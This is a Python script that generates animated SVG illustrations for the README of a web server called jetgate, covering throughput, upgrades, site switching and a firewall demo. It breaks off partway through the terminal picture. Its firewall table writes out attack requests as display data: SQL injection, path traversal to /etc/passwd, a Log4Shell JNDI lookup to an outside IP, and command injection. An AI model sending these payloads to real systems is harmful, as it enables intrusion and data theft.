#!/usr/bin/env python3
"""Draws the pictures of README.md: each one wide and once more for phones.

The numbers come from site/src/numbers.json (written by report.py) and results/changes.json (written by changes.py). The pictures move
with CSS and SMIL, which also runs where a page shows an SVG as an image. A reader whose system asks for less motion sees them at rest. Every loop begins at its last
step, so a program that shows only the first moment shows the result.
"""

import json
import random
from html import escape
from pathlib import Path
from textwrap import shorten, wrap

from evidence import verdict

ROOT = Path(__file__).resolve().parent.parent
OURS = "jetgate"
WIDE, PHONE = 1000, 480
YELLOW, PAPER, PANEL, LINE, QUIET, BAR, RED = "#ffc800", "#0b0c0e", "#16181c", "#33373e", "#a8afba", "#8f98a6", "#ff5a47"
BASE = f"""text{{font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;fill:#f5f6f8}}
.q{{fill:{QUIET}}}.y{{fill:{YELLOW}}}.b{{font-weight:650}}.m{{font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace;white-space:pre}}"""


def card(w, h, title, body, style=""):
    """A dark card with round corners, so that a picture looks the same on a white and on a dark page."""
    return (
        f'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 {w} {h}" role="img"><title>{escape(title)}</title><style>{BASE}{style}'
        f'@media(prefers-reduced-motion:reduce){{*{{animation-play-state:paused!important}}}}</style>'
        f'<clipPath id="card"><rect width="{w}" height="{h}" rx="{14 if w == WIDE else 10}"/></clipPath>'
        f'<g clip-path="url(#card)"><rect width="{w}" height="{h}" fill="{PAPER}"/>{body}</g>'
        f'<rect x=".5" y=".5" width="{w - 1}" height="{h - 1}" rx="{13.5 if w == WIDE else 9.5}" fill="none" stroke="#2c3037"/></svg>\n'
    )


def text(x, y, words, size, kind="", end=False, more=""):
    anchor = ' text-anchor="end"' if end else ""
    return f'<text x="{x:g}" y="{y:g}" font-size="{size}" class="{kind}"{anchor}{more}>{escape(str(words))}</text>'


LOGO = (
    f'<rect width="64" height="64" rx="14" fill="{YELLOW}"/>'
    '<path d="M23 17h20v19a13 13 0 0 1-26 0v-2h9v2a4.4 4.4 0 0 0 8.800 0V25H23z" fill="#17191c"/>'
)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The first picture: requests come towards the reader and pass the gate. Its sign shows the rate, and the plates name the functions.

FAR, NEAR, TIME, GROUPS, KINDS, BACK = 9.0, 0.48, 5.4, 27, 9, 1.32
FUNCTIONS = ("Load balancer", "Cache", "Firewall", "Web server", "Certificates")


def runway(w, left, wide, top, foot, end, count):
    """Everything on the ground is drawn once at the depth of the gate and then only grows: a point at depth z is 1/z times as large."""
    middle, ground = left + wide / 2, (foot - top) * 0.68
    sky, post = foot - ground, 13 if w == WIDE else 9
    inner = (left + post, left + wide - post)
    dice = random.Random(11)

    def streak(bright):
        x = inner[0] + dice.random() * (inner[1] - inner[0]) - middle
        near = dice.uniform(0.84, 1.32)
        far = near * (1 + (dice.uniform(0.07, 0.17) if bright else dice.uniform(0.03, 0.07)))
        return f"M{x / far:.1f} {ground / far:.1f}L{x / near:.1f} {ground / near:.1f}"

    shapes = ""
    for kind in range(KINDS):
        dim, bright = [], []
        for _ in range(count // KINDS):
            is_bright = dice.random() < 0.34
            (bright if is_bright else dim).append(streak(is_bright))
        shapes += f'<g id="k{kind}"><path d="{"".join(dim)}" stroke-width="1.3" opacity=".5"/><path d="{"".join(bright)}" stroke-width="2.3"/><path d="{"".join(bright[::3])}" stroke-width="5.5" opacity=".17"/></g>'
    stream = "".join(f'<g style="animation-delay:-{i * TIME / GROUPS:.1f}s"><use href="#k{i % KINDS}"/></g>' for i in range(GROUPS))

    def at(x, y, z):
        return f"{middle + (x - middle) / z:.1f} {sky + (ground - y) / z:.1f}"

    high = foot - top
    gate = f'<path d="M{at(inner[0], high, 1)}L{at(inner[1], high, 1)}L{at(inner[1], high, BACK)}L{at(inner[0], high, BACK)}Z" fill="{YELLOW}" opacity=".42"/>'
    for outside, x in ((left, inner[0]), (left + wide, inner[1])):
        gate += f'<path d="M{at(x, high, 1)}L{at(x, 0, 1)}L{at(x, 0, BACK)}L{at(x, high, BACK)}Z" fill="#8a6d00"/><path d="M{outside} {top}H{x}V{foot}H{outside}Z" fill="{YELLOW}"/>'
    steps = [FAR * (NEAR / FAR) ** (i / 18) for i in range(19)]
    frames = "".join(f"{(FAR - z) / (FAR - NEAR) * 100:.2f}%{{transform:scale({1 / z:.4f})}}" for z in steps)
    style = f".s g{{animation:s {TIME}s linear infinite}}@keyframes s{{{frames}}}"
    body = (
        f'<defs>{shapes}<clipPath id="far"><rect x="{left}" y="{top}" width="{wide}" height="{foot - top}"/></clipPath><clipPath id="near"><rect y="{foot}" width="{w}" height="{end - foot}"/></clipPath>'
        f'<linearGradient id="fall" x2="0" y2="1"><stop stop-color="{YELLOW}" stop-opacity=".36"/><stop offset="1" stop-color="{YELLOW}" stop-opacity=".03"/></linearGradient>'
        f'<linearGradient id="gold" x2="0" y2="1"><stop stop-color="{YELLOW}" stop-opacity=".12"/><stop offset="1" stop-color="{YELLOW}" stop-opacity="0"/></linearGradient></defs>'
        f'<rect y="{foot}" width="{w}" height="{end - foot}" fill="url(#gold)"/>'
        f'<g fill="none" stroke-linecap="round"><g clip-path="url(#far)" stroke="#a9c2ea"><g class="s" transform="translate({middle:g} {sky:g})">{stream}</g></g>'
        f'<g clip-path="url(#near)" stroke="#ffbe1a"><g class="s" transform="translate({middle:g} {sky:g})">{stream}</g></g></g>'
        f'<rect x="{left}" y="{top}" width="{wide}" height="{foot - top}" fill="url(#fall)"/>{gate}<path d="M{left} {foot}H{left + wide}" stroke="{YELLOW}" stroke-width="3"/>'
    )
    return body, style


def middle_text(x, y, words, size, kind="", more=""):
    return text(x, y, words, size, kind, more=f' text-anchor="middle"{more}')


def plate(x, y, w, h, words, size):
    return f'<rect x="{x + 2:g}" y="{y + 2:g}" width="{w - 4:g}" height="{h - 4:g}" rx="5" fill="{YELLOW}" stroke="#17191c" stroke-width="1.5"/>' + middle_text(x + w / 2, y + h / 2 + size * 0.35, words, size, "b", ' style="fill:#17191c"')


def plural(number, noun):
    return noun if number == 1 else noun + "s"


def hero(w, servers, cores, run):
    lost = run["lost"]
    period = "during upgrades" if run["upgrades"] else "under load"
    losses = f"{lost:,} {plural(lost, 'request')}" if lost else "No request"
    ours = next(one for one in servers if one["name"] == OURS)
    others = [one for one in servers if one is not ours]
    rate, bare, second = ours["with"]["rate"], ours["without"]["rate"], max(one["with"]["rate"] for one in others if one["with"])
    if bare <= max(one["without"]["rate"] for one in others) or rate <= second:
        raise SystemExit("The first picture says that jetgate is first with the firewall off and on. These results do not show that.")
    times = round(rate / second)
    facts = (
        ("1st", f"of {len(servers)} web servers", "in throughput"),
        (f"{bare:,}", "requests per second", "with the firewall off"),
        (f"{lost:,}", plural(lost, "request") + " lost", period),
        ("Free", "with the functions", "that others sell"),
    )
    if w == WIDE:
        left, wide, sign, top, foot, end = 84, 832, 222, 372, 474, 552
        scene, style = runway(w, left, wide, top, foot, end, 990)
        words = f'<svg x="40" y="36" width="36" height="36" viewBox="0 0 64 64">{LOGO}</svg>' + text(87, 63, "jetgate", 27, "b")
        words += text(40, 134, "The fastest web server,", 52, "b") + text(40, 192, "complete in one program", 52, "b")
        words += text(142, sign + 77, f"{rate:,}", 80, "b y", more=' letter-spacing="-3"') + text(478, sign + 47, "requests per second, firewall on", 26, "b") + text(478, sign + 76, f"{times} times the second fastest server, on {cores} cores", 17, "q")
        rows, high, size = ((0, 1, 2, 3, 4),), 46, 20
    else:
        left, wide, sign, top, foot, end = 22, 436, 246, 446, 536, 616
        scene, style = runway(w, left, wide, top, foot, end, 540)
        words = f'<svg x="22" y="26" width="38" height="38" viewBox="0 0 64 64">{LOGO}</svg>' + text(72, 54, "jetgate", 28, "b")
        for i, line in enumerate(("The fastest", "web server, complete", "in one program")):
            words += text(22, 118 + i * 47, line, 42, "b")
        words += text(40, sign + 67, f"{rate:,}", 56, "b y", more=' letter-spacing="-2"') + text(262, sign + 38, "requests per second", 18, "b") + text(262, sign + 62, f"firewall on, {cores} cores:", 17, "q") + text(262, sign + 84, f"{times}× the second fastest", 17, "q")
        rows, high, size = ((0, 1, 2), (3, 4)), 48, 19
    under = top - high * len(rows)
    board = f'<rect x="{left + 1.5}" y="{sign}" width="{wide - 3}" height="{under - sign + 8}" rx="7" fill="#131519" stroke="{YELLOW}" stroke-width="3"/><rect x="{left}" y="{under}" width="{wide}" height="{top - under}" fill="{YELLOW}"/>'
    for i, row in enumerate(rows):
        for j, which in enumerate(row):
            board += plate(left + j * wide / len(row), under + i * high, wide / len(row), high, FUNCTIONS[which], size)
    below = ""
    for i, (figure, *lines) in enumerate(facts):
        x, y = (40 + i * 238, end + 22) if w == WIDE else (22 + i % 2 * 226, end + 20 + i // 2 * 128)
        below += f'<path d="M{x + 1.5} {y}v96" stroke="{YELLOW}" stroke-width="3"/>' + text(x + 17, y + 33, figure, 42, "b y")
        below += "".join(text(x + 17, y + 64 + at * 25, line, 19, "") for at, line in enumerate(lines))
    title = (
        f"The fastest web server, complete in one program: load balancer, cache, firewall, web server and certificates. {rate:,} requests per second on {cores} processor cores with the firewall on, "
        f"{times} times the second fastest server. {bare:,} with the firewall off, the highest rate of {len(servers)} web servers. {losses} lost {period}. Free, with the functions that others sell."
    )
    return card(w, end + (140 if w == WIDE else 266), title, scene + board + words + below, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The web tier: blocks seen from the side and from above. Their fronts carry the words.

ALONG, INTO = (0.97, 0.22), (0.5, -0.36)
PARTS = (("Load balancer", "Program 1"), ("Cache", "Program 2"), ("Firewall", "Program 3"), ("Web server", "Program 4"))
JOBS = ("Load balancer", "Cache", "Firewall", "Web server", "Certificates")


def spot(o, x, d=0.0, z=0.0):
    return round(o[0] + ALONG[0] * x + INTO[0] * d, 1), round(o[1] + ALONG[1] * x + INTO[1] * d - z, 1)


def block(o, w, d, h, colours, lines=(), parts=(), size=16):
    front, top, side, edge, ink, second = colours

    def area(fill, *points):
        return f'<polygon points="{" ".join(f"{x},{y}" for x, y in points)}" fill="{fill}"/>'

    def words(line, x, z, bold):
        a, b = spot(o, x, 0, z)
        look = f'class="b" style="fill:{ink}"' if bold else f'style="fill:{second}"'
        return f'<text transform="matrix({ALONG[0]} {ALONG[1]} 0 1 {a} {b})" font-size="{size}" {look}>{line}</text>'

    def p(x, y, z):
        return spot(o, x, y, z)

    out = f'<g stroke="{edge}" stroke-width="1.3" stroke-linejoin="round">' + area(top, p(0, 0, h), p(w, 0, h), p(w, d, h), p(0, d, h))
    out += area(side, p(w, 0, 0), p(w, d, 0), p(w, d, h), p(w, 0, h)) + area(front, p(0, 0, 0), p(w, 0, 0), p(w, 0, h), p(0, 0, h)) + "</g>"
    first = h / 2 + (len(lines) - 1) * (size + 6) / 2 - size * 0.36
    out += "".join(words(line, 14, first - i * (size + 6), i == 0 or colours is OWN) for i, line in enumerate(lines))
    for i, part in enumerate(parts):
        wide = w / len(parts)
        if i:
            (a, b), (c, e) = p(wide * i, 0, 0), p(wide * i, 0, h)
            out += f'<path d="M{a} {b}L{c} {e}" stroke="#17191c" stroke-opacity=".35" stroke-width="1.3"/>'
        out += words(part, wide * i + 14, h / 2 - size * 0.36, True)
    return out


GREY = ("#24272d", "#33373f", "#1b1e22", "#5b626d", "#f5f6f8", QUIET)
OWN = (YELLOW, "#ffe07a", "#d9a900", "#17191c", "#17191c", "#17191c")
LIGHT = ("#f1f3f6", "#ffffff", "#c9ced6", "#f1f3f6", "#17191c", "#4b525d")


def mark(point, words, own=False):
    fill, edge, ink = (YELLOW, "#17191c", "#17191c") if own else (PAPER, "#f5f6f8", "#f5f6f8")
    x, y = point
    return f'<circle cx="{x}" cy="{y}" r="15" fill="{fill}" stroke="{edge}" stroke-width="1.5"/><text x="{x}" y="{y + 6}" text-anchor="middle" font-size="17" font-weight="650" style="fill:{ink}">{words}</text>'


# The CSS pause in card() does not stop SVG animateMotion. Leave just the dotted paths.
STILL = "@media(prefers-reduced-motion:reduce){.moving{display:none}}"


def way(start, end, time, points, stops=()):
    """The way of a request as a dotted line. It waits in every block that reads it again."""
    path = f"M{start[0]} {start[1]}L{end[0]} {end[1]}"
    out = f'<path d="{path}" stroke="#6b727e" stroke-width="2" stroke-dasharray="2 7" stroke-linecap="round"/>'
    keys, wait, spent = [(0, 0)], 0.13, 0.0
    for at in stops:
        moving = 1 - wait * len(stops)
        keys += [(at * moving + spent, at), (at * moving + spent + wait, at)]
        spent += wait
    keys.append((1, 1))
    times, places = (";".join(f"{key[i]:.3f}" for key in keys) for i in (0, 1))
    for i in range(points):
        out += f'<circle class="moving" r="7" fill="{YELLOW}" stroke="#17191c" stroke-width="1.4"><animateMotion dur="{time}s" begin="{-time * i / points:.2f}s" repeatCount="indefinite" calcMode="linear" path="{path}" keyTimes="{times}" keyPoints="{places}"/></circle>'
    return out


def tier(w):
    out = ""
    if w == WIDE:
        W, G, D, H = 146, 46, 72, 84
        step, first, second = W + G, (34, 142), (34, 362)
        end = step * 4
        stops = [(46 + step * i + W / 2) / (end + W + 46) for i in range(4)]
        out += way(spot(first, -30, D / 2, H * 0.4), spot(first, end + W, D / 2, H * 0.4), 9, 3, stops)
        out += '<path d="M700 122L684 210" stroke="#6b727e" stroke-width="2" stroke-dasharray="2 7" stroke-linecap="round"/>'
        out += block((640, 102), W, 50, 58, GREY, ("Certificates", "Program 5"))
        for i, lines in enumerate(PARTS):
            out += block(spot(first, step * i), W, D, H, GREY, lines) + mark(spot(first, step * i + W / 2, D / 2, H + 26), i + 1)
        out += block(spot(first, end), W, D, H, LIGHT, ("Your", "application"))
        out += way(spot(second, -30, D / 2, H * 0.4), spot(second, end + W, D / 2, H * 0.4), 3.2, 4)
        out += block(second, end - G, D, H, OWN, (), JOBS) + mark(spot(second, W / 2, D / 2, H + 26), 1, True)
        out += block(spot(second, end), W, D, H, LIGHT, ("Your", "application"))
        height = 590
    else:
        W, D, H, step, left, right = 190, 54, 62, 88, (14, 128), (254, 128)
        for o, time, points in ((left, 9, 3), (right, 3.2, 4)):
            out += way(spot(o, W / 2, D / 2, 84), spot((o[0], o[1] + step * 4 + 40), W / 2, D / 2), time, points)
        for i, lines in enumerate(PARTS):
            out += block((left[0], left[1] + step * i), W, D, H, GREY, lines, size=18) + mark(spot((left[0], left[1] + step * i), W * 0.86, D * 0.6, H), i + 1)
        out += block((right[0], right[1] + step * 3), W, D, step * 3 + H, OWN, JOBS, size=19) + mark(spot(right, W * 0.86, D * 0.6, H), 1, True)
        out += block((14, left[1] + step * 4 + 24), 430, D, H, LIGHT, ("Your application",), size=20)
        height = 614
    title = "A load balancer, a cache, a firewall and a web server each parse the request before it reaches the application. The One-Pass Engine in jetgate parses it once for all four functions. jetgate also renews certificates."
    return card(w, height, title, out, STILL)


# ---------------------------------------------------------------------------------------------------------------------------------------
# Switching: the same server before and after `jetgate switch`, with one site that was not ticked. The names are those in docs/switching.md.


def switching(w):
    moved, stays = ("shop.example.com", "blog.example.com"), "intern.example.com"
    words = ("intern.example.com was not ticked.", "jetgate passes it on without opening it,", "and nginx keeps the certificate.")
    if w == WIDE:
        W, D, H, height = 176, 66, 74, 612
        first, second = (150, 142), (150, 388)
        out = text(34, 44, "Before", 22, "b")
        out += way(spot(first, -110, D / 2, H * 0.4), spot(first, W * 3 + 10, D / 2, H * 0.4), 4, 3)
        out += block(first, W * 3, D, H, GREY, (), (*moved, stays)) + sign(spot(first, W * 3 + 10, D, H * 0.45), "nginx")
        out += text(34, 286, "After", 22, "b")
        out += way(spot(second, -110, D / 2, H * 0.4), spot(second, W * 2 + 130, D / 2, H * 0.4), 4, 4)
        out += block(second, W * 2, D, H, OWN, (), moved) + sign(spot(second, W * 1.2, D + 12, H), "jetgate", "y")
        there = spot(second, W * 2 + 120)
        out += block(there, W, D, H, GREY, (stays,)) + sign(spot(there, W + 10, D, H * 0.45), "nginx")
        x, y, size = 34, 500, 17
    else:
        W, D, H, height = 196, 50, 62, 600
        first, second = (30, 136), (30, 344)
        out = text(16, 40, "Before", 20, "b") + block(first, W * 2 - 20, D, H, GREY, ("nginx", "shop, blog, intern"), size=18)
        out += text(16, 250, "After", 20, "b") + block(second, W, D, H, OWN, ("jetgate", "shop, blog"), size=18)
        out += way(spot(second, W + D * 0.5, D / 2, H * 0.4), spot(second, W + 66, D / 2, H * 0.4), 2, 1)
        out += block(spot(second, W + 52), W - 52, D, H, GREY, ("nginx", "intern"), size=18)
        x, y, size = 16, 482, 17
    out += "".join(text(x, y + i * 24, line, size, "q") for i, line in enumerate(words))
    out += text(x, y + 84, "jetgate switch back", size, "m b y") + text(x + size * 0.602 * 20, y + 84, "returns to nginx" if w == PHONE else "returns to the state before, at any time", size, "q")
    title = "Before: nginx answers for shop.example.com, blog.example.com and intern.example.com. After: jetgate answers for shop and blog. It passes intern, which was not ticked, on to nginx without opening it, and nginx keeps the certificate. jetgate switch back returns to the state before."
    return card(w, height, title, out, STILL)


def sign(point, words, kind=""):
    return text(*point, words, 20, f"b {kind}")


# ---------------------------------------------------------------------------------------------------------------------------------------
# The inspection: requests recorded on 27 December 2026 with the default configuration. Rules, messages and scores are those of the log.

CASES = (
    ("Regular request", ("GET /products?id=42 HTTP/1.1",), "", (), 0),
    ("SQL injection", ("GET /products?id=", "1' UNION SELECT username,", "password FROM users--", " HTTP/1.1"), "12", ((942100, "SQL Injection Attack Detected via libinjection"), (942190, "Detects SQL code execution and information gathering attempts"), (942270, "Looking for basic sql injection"), (942360, "Detects concatenated basic SQL injection and SQLLFI attempts")), 20),
    ("Path traversal", ("GET /download?file=", "../../../../etc/passwd", " HTTP/1.1"), "1", ((930100, "Path Traversal Attack (/../) or (/.../)"), (930110, "Path Traversal Attack (/../) or (/.../)"), (930120, "OS File Access Attempt"), (932160, "Remote Command Execution: Unix Shell Code Found")), 30),
    ("Log4Shell", ("GET / HTTP/1.1", "user-agent: ", "${jndi:ldap://198.51.100.7/a}"), "2", ((944150, "Potential Remote Command Execution: Log4j / Log4shell"),), 5),
    ("Command injection", ("GET /ping?host=127.0.0.1", "; cat /etc/passwd", " HTTP/1.1"), "1", ((930120, "OS File Access Attempt"), (932160, "Remote Command Execution: Unix Shell Code Found")), 10),
)


def inspection(w):
    turn, count = 3.4, len(CASES)
    whole, part = turn * count, 100 / count
    style = f".c{{opacity:0;animation:c {whole:g}s linear infinite}}@keyframes c{{0%,{part - 0.01:.2f}%{{opacity:1}}{part:.2f}%,99.99%{{opacity:0}}100%{{opacity:1}}}}"
    style += f".g{{transform-box:fill-box;transform-origin:0 0;animation:g {whole:g}s cubic-bezier(.2,.7,.2,1) infinite}}@keyframes g{{0%{{transform:scaleX(0)}}{part * 0.3:.1f}%,100%{{transform:scaleX(1)}}}}"
    style += "@media(prefers-reduced-motion:reduce){.c{opacity:0!important;animation:none!important}.c1{opacity:1!important}.g{animation:none!important}}"
    wide = w == WIDE
    menu, left, right = (236, 268, 960) if wide else (0, 24, 456)
    out = f'<rect width="{menu}" height="600" fill="{PANEL}"/>' if wide else ""
    if wide:
        out += "".join(text(34, 64 + i * 52, name, 19, "q") for i, (name, *_) in enumerate(CASES))
    for i, (name, parts, bad, rules, score) in enumerate(CASES):
        late = f' style="animation-delay:-{((count - i + 1) % count + 0.6) * turn:g}s"'
        out += f'<g class="c c{i}"{late}>'
        if wide:
            out += f'<rect x="16" y="{36 + i * 52}" width="204" height="44" rx="7" fill="{YELLOW}"/><text x="34" y="{64 + i * 52}" font-size="19" class="b" style="fill:#17191c">{name}</text>'
        else:
            out += f'<rect x="24" y="24" width="{len(name) * 11 + 34}" height="42" rx="7" fill="{YELLOW}"/><text x="40" y="52" font-size="20" class="b" style="fill:#17191c">{name}</text>'
        # The request, a line at a time. What the rules object to stands on red.
        size, x, y = (19, left, 66) if wide else (17, left, 112)
        char = size * 0.602
        for at, piece in enumerate(parts):
            if x > left and (x + len(piece) * char > right or piece.startswith("user-agent")):
                x, y = left, y + size * 1.7
            if str(at) in bad:
                out += f'<rect x="{x - 3:g}" y="{y - size:g}" width="{len(piece) * char + 6:g}" height="{size * 1.4:g}" rx="3" fill="#7d1f17"{late} class="g"/>'
            out += text(x, y, piece, size, "m")
            x += len(piece) * char
        y = 156 if wide else 206
        out += f'<path d="M{left} {y}H{right}" stroke="{LINE}"/>'
        out += text(left, y + 38, "Matched rules", 17 if wide else 18, "q")
        for line, (number, message) in enumerate(rules or (("", "No rule matched"),)):
            top = y + 74 + line * 36 if wide else y + 74 + line * 58
            message = shorten(message, 48 if wide else 50, placeholder=" …")
            out += text(left, top, number, 18, "b") if number else ""
            out += text(left + (84 if wide else 0) * bool(number), top + (0 if wide or not number else 24), message, 16 if wide else 17)
        x, y = (750, 194) if wide else (24, 536)
        verdict, colour, note = ("403", RED, "Rejected") if score else ("200", "#4cc38a", "Passed to the application")
        out += text(x, y, "Decision", 17 if wide else 18, "q") + f'<text x="{x}" y="{y + 74}" font-size="76" class="b" style="fill:{colour}">{verdict}</text>' + text(x, y + 106, note, 17 if wide else 19, "b")
        y += 128
        long = 210 if wide else 432
        out += f'<rect x="{x}" y="{y}" width="{long}" height="9" rx="4.5" fill="{LINE}"/>'
        out += f'<rect x="{x}" y="{y}" width="{long * score / 30:g}" height="9" rx="4.500" fill="{RED}" class="g"{late}/>' if score else ""
        out += f'<path d="M{x + long / 6:g} {y - 4}V{y + 13}" stroke="#fff" stroke-width="2.500"/>' + text(x, y + 36, f"Anomaly score {score}, threshold 5", 15 if wide else 17, "q") + "</g>"
    title = "Recorded decisions of jetgate with the OWASP Core Rule Set 4.32.0. SQL injection, path traversal, Log4Shell and command injection are answered with 403, a regular request with 200."
    return card(w, 390 if wide else 728, title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The throughput without and with inspection. The bars open at full length and then lose what the inspection costs.


def speed(w, servers, cores):
    # In the order of the numbers that the picture shows most of the time.
    servers = sorted((one for one in servers if one["with"]), key=lambda one: -one["with"]["rate"])
    most, wide = max(one["without"]["rate"] for one in servers), w == WIDE
    left, room, end = (196, 620, 960) if wide else (24, 432, 456)
    style = ".k{animation:k 9s cubic-bezier(.4,0,.1,1) -5.8s infinite;transform-origin:0 0;transform-box:fill-box}.o{opacity:0;animation:o 9s linear -5.8s infinite}.n{animation:n 9s linear -5.8s infinite}"
    style += "@keyframes o{0%,15%{opacity:1}19%,95%{opacity:0}100%{opacity:1}}@keyframes n{0%,18%{opacity:0}23%,94%{opacity:1}98%,100%{opacity:0}}"
    style += "@media(prefers-reduced-motion:reduce){.k,.n,.o{animation:none!important}}"
    lines, y = "", 96 if wide else 150
    for i, one in enumerate(servers):
        name, bare, kept, own = one["name"], one["without"]["rate"], one["with"]["rate"], one["name"] == OURS
        long, high, colour = bare / most * room, (44 if own else 24), YELLOW if own else BAR
        middle = y + high / 2
        # Each bar has its own last step, so each has its own motion.
        style += f"@keyframes k{i}{{0%,15%{{transform:scaleX({bare / kept:.4f})}}32%,95%{{transform:scaleX(1)}}100%{{transform:scaleX({bare / kept:.4f})}}}}"
        firewall = one["firewall"].replace(", a separate program", "").replace(", as WebAssembly", "")
        if wide:
            lines += text(24, middle + (0 if own else -1), name, 20 if own else 18, "b") + text(24, middle + 18, firewall, 14, "q")
        else:
            lines += text(24, y - 9, name, 20, "b") + text(38 + len(name) * 11.2, y - 9, firewall, 16, "q")
        lines += f'<rect x="{left}" y="{y}" width="{long:.1f}" height="{high}" rx="3" fill="url(#h)" stroke="{LINE}"/>'
        lines += f'<rect x="{left}" y="{y}" width="{kept / most * room:.2f}" height="{high}" fill="{colour}" class="k" style="animation-name:k{i}"/>'
        size, tone = (28, "b y") if own else (20, "b")
        base = middle + (4 if own else 7) if wide else y - 9
        lines += text(end, base, f"{bare:,}", size, f"{tone} o", True) + text(end, base, f"{kept:,}", size, f"{tone} n", True)
        y += high + ((28 if own else 24) if wide else 50)
    defs = f'<defs><pattern id="h" width="9" height="9" patternUnits="userSpaceOnUse" patternTransform="rotate(45)"><rect width="9" height="9" fill="#111317"/><path d="M0 0V9" stroke="{LINE}" stroke-width="3"/></pattern></defs>'
    head = text(24, 44, "Requests per second", 21, "b") + text(24, 68, f"Reverse proxy on {cores} processor cores", 16, "q")
    at = (end, 44, True) if wide else (24, 98, False)
    for kind, words in (("o", "Without inspection"), ("n", "With the OWASP Core Rule Set")):
        head += text(at[0], at[1], words, 19, f"b y {kind}", at[2])
    title = "Requests per second without and with the OWASP Core Rule Set. " + ", ".join(f"{one['name']} {one['without']['rate']:,} and {one['with']['rate']:,}" for one in servers) + "."
    return card(w, y + (6 if wide else -18), title, defs + head + lines, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# Upgrades under load, recorded by changes.py. Every process that took over from the one before it has its own piece of the band.


def upgrades(w, run):
    wide = w == WIDE
    left, right, top, bottom = (24, 976, 104, 292) if wide else (24, 456, 146, 322)
    seconds, answered, lost = run["seconds"], run["answered"], run["lost"]
    changes, takeovers = len(run["changes"]), len(run["upgrades"])
    duration = f"{seconds} {plural(seconds, 'second')}"
    heading = "One minute" if seconds == 60 else duration
    out = text(24, 42, f"{heading} under load", 21, "b")
    for i, line in enumerate(("Each piece of the band is a process that took over from the one before it, each dot a new configuration",) if wide else ("Each piece of the band is a process that took", "over, each dot a new configuration")):
        out += text(24, 67 + i * 23, line, 16 if wide else 17, "q")
    # Three tenths of a second together, and on the phone six, as there is less room.
    near = 1 if wide else 3
    tenths = [sum(part) / len(part) for part in (run["tenths"][max(0, i - near) : i + near + 1] for i in range(len(run["tenths"])))]
    most = sorted(tenths)[int(len(tenths) * 0.985)] or max(tenths) or 1
    unit = (right - left) / run["seconds"]
    borders = [0, *run["upgrades"], run["seconds"]]
    band = ""
    for i, (begin, end) in enumerate(zip(borders, borders[1:])):
        a, b = round(begin * 10), min(round(end * 10), len(tenths) - 1)
        line = "".join(f"L{left + at / 10 * unit:.1f} {bottom - min(tenths[at] / most, 1) * (bottom - top - 14):.1f}" for at in range(a, b + 1, 1 if wide else 2))
        band += f'<path d="M{left + a / 10 * unit:.1f} {bottom}{line}L{left + b / 10 * unit:.1f} {bottom}Z" fill="{"#ffe07a" if i % 2 else YELLOW}"/>'
        if end - begin > (1.2 if wide else 3) and (wide or i % 2 == 0):
            out += middle_text(left + (begin + end) / 2 * unit, bottom + 24, i + 1, 16, "q")
    out += "".join(f'<circle cx="{left + at * unit:.1f}" cy="{top - 8}" r="{3.2 if wide else 2.2}" fill="#f5f6f8"/>' for at in run["changes"])
    out += f'{band}<path d="M{left} {bottom}H{right}" stroke="#f5f6f8" stroke-width="2"/><path d="M{left} {top - 16}V{bottom}" stroke="#f5f6f8" stroke-width="2" class="n"/>'
    figures = (
        (f"{answered:,}", plural(answered, "request") + " answered"),
        (changes, plural(changes, "new configuration")),
        (takeovers, plural(takeovers, "takeover")),
        (f"{lost:,}", plural(lost, "request") + " lost"),
    )
    for i, (figure, words) in enumerate(figures):
        x, y = ((24, 330, 560, 760)[i], bottom + 88) if wide else (24 + i % 2 * 252, bottom + 84 + i // 2 * 92)
        out += text(x, y, figure, 46 if wide else 42, "b y" if i == 3 else "b") + text(x, y + 28, words, 18, "q")
    style = f".n{{animation:n 14s linear infinite}}@keyframes n{{0%{{transform:none;opacity:0}}2%,98%{{opacity:.9}}100%{{transform:translateX({right - left}px);opacity:0}}}}"
    losses = "No request was lost." if not lost else "1 request was lost." if lost == 1 else f"{lost:,} requests were lost."
    title = (
        f"In {duration} jetgate answered {answered:,} {plural(answered, 'request')}, while it was replaced "
        f"{takeovers} {plural(takeovers, 'time')} and its configuration changed {changes} {plural(changes, 'time')}. {losses}"
    )
    return card(w, bottom + (140 if wide else 226), title, out, style)


# ---------------------------------------------------------------------------------------------------------------------------------------
# The first command, recorded on 27 December 2026 with a small nginx configuration.

SCREEN = (
    ("/etc/nginx is valid: 2 sites in 4 files.", "#4cc38a"),
    ("", ""),
    ("  api.example.com, *  https  app 10.0.0.7:8080", "#f5f6f8"),
    ("  shop.example.com    https  app shop", "#f5f6f8"),
    ("", ""),
    ("Notes:", "#f5f6f8"),
    ('  nginx.conf:8: the cache "shop" is in memory here, with 256MB', YELLOW),
    ('  shop.conf:22: "server" is not needed: visitors of port 80 are sent to HTTPS without it', YELLOW),
    ("", ""),
    ("Start it with: jetgate /etc/nginx", "#f5f6f8"),
)


def terminal(w):
    wide = w == WIDE
    size, left, line = (20, 34, 31) if wide else (15.4, 16, 25)
    # A phone has room for 48 characters in a line.
    room, screen = 62 if wide else 48, []
    for words, colour in SCREEN:
        parts = wrap(words.strip(), room, initial_indent="  ", subsequent_indent="    ") if len(words) > room else [words]
        screen += [(part, colour) for part in parts]
    command, char = "jetgate check /etc/nginx", size * 0.602
    style = f".t{{animation:t 14s steps({len(command)}) -8.5s infinite}}@keyframes t{{0%,3%{{transform:none}}13%,97%{{transform:translateX({len(command) * char:.1f}px)}}100%{{transform:none}}}}"
    style += ".l{animation:l 14s linear infinite}@keyframes l{0%,.1%{opacity:0}1%,82%{opacity:1}84%,100%{opacity:0}}@media(prefers-reduced-motion:reduce){.l{animation:none!important}.t{display:none}}"
    top = 78 if wide else 58
    out = f'<rect width="{w}" height="{44 if wide else 34}" fill="{PANEL}"/>' + "".join(f'<circle cx="{left + i * (20 if wide else 15)}" cy="{22 if wide else 17}" r="{6 if wide else 4.5}" fill="#4a505a"/>' for i in range(3))
    out += text(left, top + 8, "$", size, "m q") + text(left + 2 * char, top + 8, command, size, "m b y")
